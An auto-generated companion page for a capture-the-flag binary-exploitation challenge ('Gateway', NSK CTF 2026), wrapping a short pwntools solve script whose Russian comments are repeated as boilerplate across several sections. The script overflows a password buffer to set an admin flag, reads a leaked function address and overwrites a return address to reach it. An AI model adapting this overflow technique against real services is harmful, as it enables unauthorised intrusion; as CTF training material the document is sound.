# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B5308F78270A899`
> Repository: acisoru/NSK-CTF-2026
> Original path: pwn/Gateway/solve/exploit.py
> Source: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/pwn/Gateway/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** NSK CTF 2026
**Difficulty:** 

## Description

!/usr/bin/env python3 Удалённое подключение 1. Переполнение в check_password: 20 байт 'A' (16 буфера + 4 is_admin) 2. Получаем адрес get_flag из вывода меню 3. Выбираем пункт меню 1 4. Второе переполнение: 48 байт 'A' + адрес get_flag (little-endian) 5. Интерактивный режим

## Concept

!/usr/bin/env python3 Удалённое подключение 1. Переполнение в check_password: 20 байт 'A' (16 буфера + 4 is_admin) 2. Получаем адрес get_flag из вывода меню 3. Выбираем пункт меню 1 4. Второе переполнение: 48 байт 'A' + адрес get_flag (little-endian) 5. Интерактивный режим

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 Удалённое подключение 1. Переполнение в check_password: 20 байт 'A' (16 буфера + 4 is_admin) 2. Получаем адрес get_flag из вывода меню 3. Выбираем пункт меню 1 4. Второе переполнение: 48 байт 'A' + адрес get_flag (little-endian) 5. Интерактивный режим

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *

# Удалённое подключение
p = remote('{target_ip}', 10001)

# 1. Переполнение в check_password: 20 байт 'A' (16 буфера + 4 is_admin)
p.sendline(b'A' * 20)

# 2. Получаем адрес get_flag из вывода меню
p.recvuntil(b'The flag function is at ')
get_flag_addr = int(p.recvline().strip(), 16)
log.info(f'get_flag address: {hex(get_flag_addr)}')

# 3. Выбираем пункт меню 1
p.sendline(b'1')
p.recvuntil(b'Enter secret key: ')

# 4. Второе переполнение: 48 байт 'A' + адрес get_flag (little-endian)
payload = b'A' * 48 + p32(get_flag_addr)
p.sendline(payload)

# 5. Интерактивный режим
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `acisoru/NSK-CTF-2026`
- Path: `pwn/Gateway/solve/exploit.py`
- Commit: `137617ff65d9cad5a2bd245984a6d4d0d6d0013d`
- URL: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/pwn/Gateway/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
